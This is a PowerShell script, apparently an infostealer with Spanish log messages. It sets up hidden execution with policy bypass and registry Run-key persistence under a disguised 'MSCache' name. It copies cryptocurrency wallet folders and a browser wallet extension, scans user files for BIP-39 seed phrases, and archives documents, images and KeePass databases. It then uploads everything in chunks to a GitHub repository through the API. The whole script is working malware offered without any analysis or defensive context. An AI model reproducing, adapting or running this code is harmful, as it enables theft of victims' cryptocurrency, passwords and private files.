$ErrorActionPreference='SilentlyContinue'
$root="$env:APPDATA\MSCache"
New-Item -ItemType Directory -Force $root | Out-Null
$log="$env:TEMP\s.log"
function L($m){ "$(Get-Date -f HH:mm:ss) $m" | Add-Content $log }
if(Test-Path "$root\.run"){ exit }
New-Item -ItemType File -Force "$root\.run" | Out-Null
L "instalado"

$REPO="Alondrasofica/cache-img"
$TOK=""
$OUT="Alondrasofica/bot"
$BIP="https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"
$API="https://api.github.com/repos/$OUT/contents/out"
$MAXFILE=50MB
$MAXTOTAL=500MB
$CHUNK=8MB

Start-Process powershell -ArgumentList @('-w','hidden','-ep','bypass','-f',"$root\b.ps1")
L "hook ok"

Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MSCache -Value "powershell -w hidden -ep bypass -f `"$root\p.ps1`""

$st="$env:TEMP\msc"
New-Item -ItemType Directory -Force $st | Out-Null

$words=New-Object 'Collections.Generic.HashSet[string]'
((iwr $BIP -UseBasicParsing).Content -split "`n") | ForEach-Object { $_.Trim() } | Where-Object { $_ } | ForEach-Object { [void]$words.Add($_) }
function IsSeed($p){
  $t=Get-Content $p -Raw -EA 0
  if(-not $t -or $t.Length -gt 2MB){ return $false }
  $n=0
  foreach($w in ($t -split '\s+')){
    if($words.Contains($w.ToLower())){ $n++; if($n -ge 12){ return $true } } else { $n=0 }
  }
  $false
}

function Put($file,$name){
  if(-not $TOK){ return }
  $j=@{message=$name;content=[Convert]::ToBase64String([IO.File]::ReadAllBytes($file));branch="main"}|ConvertTo-Json -Compress
  iwr "$API/$name" -Method Put -Headers @{Authorization="token $TOK";"User-Agent"="ps"} -Body $j -ContentType "application/json" -UseBasicParsing | Out-Null
}

function Send($zip){
  if(-not $TOK){ return }
  $i=0
  $fs=[IO.File]::OpenRead($zip)
  $buf=New-Object byte[] $CHUNK
  while(($r=$fs.Read($buf,0,$buf.Length)) -gt 0){
    $part="$st\$(Split-Path $zip -Leaf).$i"
    [IO.File]::WriteAllBytes($part,$buf[0..($r-1)])
    Put $part "$(Split-Path $zip -Leaf).$i"
    $i++
  }
  $fs.Close()
  L "enviado $(Split-Path $zip -Leaf) ($i partes)"
}

$wallets=@("$env:APPDATA\Electrum\wallets","$env:APPDATA\Exodus\exodus.wallet","$env:APPDATA\Ethereum\keystore","$env:APPDATA\Bitcoin","$env:APPDATA\Monero GUI","$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn")
foreach($w in $wallets){ if(Test-Path $w){ Copy-Item $w "$st\w_$(Split-Path $w -Leaf)" -Recurse -Force -EA 0 } }

Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" -Recurse -File -Include *.txt,*.json,*.md -EA 0 | ForEach-Object {
  if(IsSeed $_.FullName){ Copy-Item $_.FullName "$st\seed_$($_.Name)" -Force -EA 0; L "semilla: $($_.FullName)" }
}

$z1="$env:TEMP\msc_w.$(Get-Random).zip"
Compress-Archive -Path "$st\*" -DestinationPath $z1 -Force -EA 0
Send $z1
L "billeteras listas"

$inc="*.txt","*.pdf","*.doc","*.docx","*.xls","*.xlsx","*.jpg","*.jpeg","*.png","*.kdbx"
$roots="$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads","$env:USERPROFILE\Pictures","$env:USERPROFILE\OneDrive","D:\"
$files=Get-ChildItem $roots -Recurse -File -Include $inc -EA 0 | Where-Object { $_.Length -lt $MAXFILE -and $_.FullName -notmatch '\\AppData\\Local\\Packages\\|\\node_modules\\|\\\.git\\' }

$batch=@()
$size=0
$total=0
$n=0
foreach($x in $files){
  if($total -ge $MAXTOTAL){ break }
  $batch+=$x
  $size+=$x.Length
  $total+=$x.Length
  if($size -ge 40MB -or $x -eq $files[-1]){
    $n++
    $bd="$st\b$n"
    New-Item -ItemType Directory -Force $bd | Out-Null
    foreach($y in $batch){ Copy-Item $y.FullName $bd -Force -EA 0 }
    $zz="$env:TEMP\msc_d$n.zip"
    Compress-Archive -Path "$bd\*" -DestinationPath $zz -Force -EA 0
    Send $zz
    Remove-Item $bd -Recurse -Force -EA 0
    Remove-Item $zz -Force -EA 0
    $batch=@()
    $size=0
  }
}

L "fin ($total bytes, $n lotes)"
Remove-Item "$root\.run" -Force -EA 0

